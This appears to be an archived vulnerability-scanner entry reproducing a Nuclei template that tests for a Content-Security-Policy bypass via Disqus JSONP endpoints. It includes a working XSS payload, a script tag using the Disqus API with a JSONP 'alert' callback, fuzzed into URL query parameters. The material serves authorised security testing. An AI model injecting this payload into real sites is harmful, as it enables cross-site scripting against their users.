---
title: 'disqus-links-csp-bypass: Content-Security-Policy Bypass - Disqus Links'
cve: ''
severity: 中危
type: ''
vendor: ''
product: disqus-links-csp-bypass
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/disqus-links-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/x6YjFfNFCWOd3Cmx-x-kMOiDCs944O-htazQFT5kqpC6o8kVR0CF6xTOKtBRuK4-C9GMXwO7E2MW5IZ63KATYE5QjWjoA9ruVO-EcUVjy99LNpxD4L8
references:
- https://www.troyhunt.com/disqus-mixed-content-problem-and-fixing-it-with-a-csp/
- https://github.com/TheYorkshireDev/disqus-csp
- https://stackoverflow.com/questions/41530097/csp-error-with-disqus-on-github-pages
- https://github.com/jekyll/jekyll/issues/7040
- https://csplite.com/csp/test66/
- https://stackoverflow.com/questions/53906633/disqus-only-works-when-scripts-fail-content-security-policy
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
---

# disqus-links-csp-bypass: Content-Security-Policy Bypass - Disqus Links

> 数据来源：[BiuPoC](https://poc.biu.life/ti/x6YjFfNFCWOd3Cmx-x-kMOiDCs944O-htazQFT5kqpC6o8kVR0CF6xTOKtBRuK4-C9GMXwO7E2MW5IZ63KATYE5QjWjoA9ruVO-EcUVjy99LNpxD4L8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：disqus-links-csp-bypass
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: disqus-links-csp-bypass

info:
  name: Content-Security-Policy Bypass - Disqus Links
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,disqus-links,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "disqus.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: disqus_links_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://links.services.disqus.com/api/ping?format=jsonp&key=cfdfcf52dffd0a702a61bad27507376d&loc=http%3A%2F%2Fabcnews.go.com%2Fblogs%2Fhealth%2F2013%2F03%2F21%2F1-in-10-u-s-deaths-blamed-on-salt%2F&subId=2329827&v=1&jsonp=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "disqus_links_csp_xss == true"
# digest: 4a0a004730450220663bb3bfa4d1f2e4d553102073f0186b50505ee874ea8e062a6a9399c19271a1022100cda2bb5d40c533038021e523cf54f39d5c8f99a9aecbc1ba66910b12d7078e78:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_disqus-links-csp-bypass-content-security-policy-bypass-disqus-links.yaml`](../../pocs/2025/2025_disqus-links-csp-bypass-content-security-policy-bypass-disqus-links.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/disqus-links-csp-bypass.yaml
- https://www.troyhunt.com/disqus-mixed-content-problem-and-fixing-it-with-a-csp/
- https://github.com/TheYorkshireDev/disqus-csp
- https://stackoverflow.com/questions/41530097/csp-error-with-disqus-on-github-pages
- https://github.com/jekyll/jekyll/issues/7040
- https://csplite.com/csp/test66/
- https://stackoverflow.com/questions/53906633/disqus-only-works-when-scripts-fail-content-security-policy
- https://aszx87410.github.io/beyond-xss/en/ch2/csp-bypass/
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
